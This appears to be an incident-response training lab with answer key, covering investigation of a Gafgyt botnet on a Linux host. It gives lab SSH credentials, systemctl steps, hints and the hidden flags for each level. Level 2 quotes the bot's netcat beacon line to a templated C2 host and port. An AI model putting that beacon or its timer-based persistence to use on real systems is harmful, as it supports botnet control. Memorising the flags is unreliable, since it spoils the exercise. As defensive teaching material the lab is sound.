### INFO_LEVEL
**Scenario Title:** Gafgyt Botnet Investigation

**Scenario Description:**
You are an incident responder tasked with investigating a suspected Gafgyt (BASHLITE) botnet infection on a Linux-based system. Your goal is to identify and analyze the malicious activities, including command-and-control (C2) communication, persistence mechanisms, and any unauthorized data collection or network attacks.

**Learning Objectives:**
- Enumerate and analyze running services to identify suspicious activities.
- Investigate systemd services and timers to uncover persistence mechanisms.
- Analyze network communication to identify C2 beacons and unauthorized network attacks.

### ACCESS_LEVEL
**Entry Host:** bot1
**Username:** cyrano
**Password:** cyrano
**Access Method:** SSH

### TRAINING_LEVEL 1
**Task Description:**
Security monitoring has detected an unusual network-facing component on the compromised host. Investigate the running services and identify the service responsible for sending beacon periodically to the C2 Server.

**Step-by-Step Solution:**
1. **List all systemd services:**
   ```bash
   systemctl list-units --type=service --all
   ```
   This command will display all systemd services, including inactive ones.

2. **Identify suspicious services:**
   Look for services with unusual names or descriptions. Pay attention to services that might be related to network communication or system health monitoring.

3. **Check the status of suspicious services:**
   ```bash
   systemctl status <service_name>
   ```
   Replace `<service_name>` with the name of the suspicious service identified in the previous step. This command will provide detailed information about the service, including its execution path and recent logs.

4. **Inspect the service unit file:**
   ```bash
   systemctl cat <service_name>
   ```
   This command will display the contents of the service unit file, which includes the `ExecStart` directive specifying the path of the script launched by the service.

5. **Analyze the script:**
   ```bash
   cat /usr/local/lib/.botcache/beacon.sh
   ```
   This script is responsible for sending beacon messages to the C2 server. The hidden flag is the name of the service responsible for this activity.

**Hidden Flag:**
The hidden flag is the name of the service responsible for sending beacon periodically to the C2 Server. In this case, the flag is `bot-beacon.service`.

**Hints:**
1. Use `systemctl list-units --type=service --all` to list all systemd services.
2. Look for services with unusual names or descriptions related to network communication or system health monitoring.
3. Use `systemctl status <service_name>` to check the status of suspicious services and identify the service responsible for beaconing.

### TRAINING_LEVEL 2
**Task Description:**
An unfamiliar network service appears to be involved in unauthorized communication with an external system. Investigate the service and determine the network port associated with this communication.

**Step-by-Step Solution:**
1. **Identify the suspicious service:**
   From the previous task, you identified the service `bot-beacon.service` as responsible for sending beacon messages to the C2 server.

2. **Inspect the service unit file:**
   ```bash
   systemctl cat bot-beacon.service
   ```
   This command will display the contents of the service unit file, which includes the `ExecStart` directive specifying the path of the script launched by the service.

3. **Analyze the script:**
   ```bash
   cat /usr/local/lib/.botcache/beacon.sh
   ```
   This script is responsible for sending beacon messages to the C2 server. The script contains the following line:
   ```bash
   nc -w 5 {{ c2_host | quote }} {{ c2_port | int }} 2>/dev/null || true
   ```
   The `c2_port` variable specifies the network port used for communication with the C2 server.

4. **Determine the C2 port:**
   The `c2_port` variable is set to `2222` in the script. This is the network port associated with the unauthorized communication.

**Hidden Flag:**
The hidden flag is the network port associated with the unauthorized communication. In this case, the flag is `2222`.

**Hints:**
1. Use `systemctl cat bot-beacon.service` to inspect the service unit file.
2. Analyze the script `/usr/local/lib/.botcache/beacon.sh` to identify the network port used for communication with the C2 server.
3. Look for the `nc` command in the script and identify the port number specified in the command.

### TRAINING_LEVEL 3
**Task Description:**
Investigators suspect that the C2 beacon service automatically resumes after the system starts and continues to execute periodically. Determine which system component is responsible for scheduling this activity.

**Step-by-Step Solution:**
1. **List all systemd timers:**
   ```bash
   systemctl list-timers --all
   ```
   This command will display all systemd timers, including inactive ones.

2. **Identify the timer associated with the suspicious service:**
   Look for timers with names related to the `bot-beacon.service`. The timer name will typically be similar to the service name but with a `.timer` suffix.

3. **Inspect the timer unit file:**
   ```bash
   systemctl cat bot-beacon.timer
   ```
   This command will display the contents of the timer unit file, which includes the `OnCalendar` directive specifying the schedule for the timer.

4. **Analyze the timer schedule:**
   The `OnCalendar` directive in the timer unit file specifies the schedule for the timer. In this case, the schedule is `*:0/1`, which means the timer will trigger every minute.

**Hidden Flag:**
The hidden flag is the name of the timer responsible for scheduling the C2 beacon service. In this case, the flag is `bot-beacon.timer`.

**Hints:**
1. Use `systemctl list-timers --all` to list all systemd timers.
2. Look for timers with names related to the `bot-beacon.service`.
3. Use `systemctl cat bot-beacon.timer` to inspect the timer unit file and identify the schedule for the timer.